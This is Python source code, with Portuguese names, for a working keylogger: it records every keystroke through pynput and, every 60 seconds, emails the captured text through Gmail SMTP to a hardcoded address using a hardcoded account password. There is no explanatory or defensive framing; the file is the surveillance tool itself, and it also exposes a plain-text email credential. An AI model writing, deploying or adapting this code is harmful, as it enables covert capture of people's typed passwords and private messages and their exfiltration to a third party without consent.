from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer, Lock

log = ""
lock = Lock()

EMAIL_ORIGEM = "demokeylogger2027@gmail.com"
EMAIL_DESTINO = "demokeylogger2027@gmail.com"
SENHA_EMAIL = "qlyiuafodypifdce"

def enviar_email():
    global log
    with lock:
        texto = log
        log = ""
    if texto:
        msg = MIMEText(texto, "plain", "utf-8")
        msg["Subject"] = "Dados Capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587, timeout=30)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar:", e)
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    with lock:
        try:
            if key.char is not None:
                log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.backspace:
                log += "[<]"

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()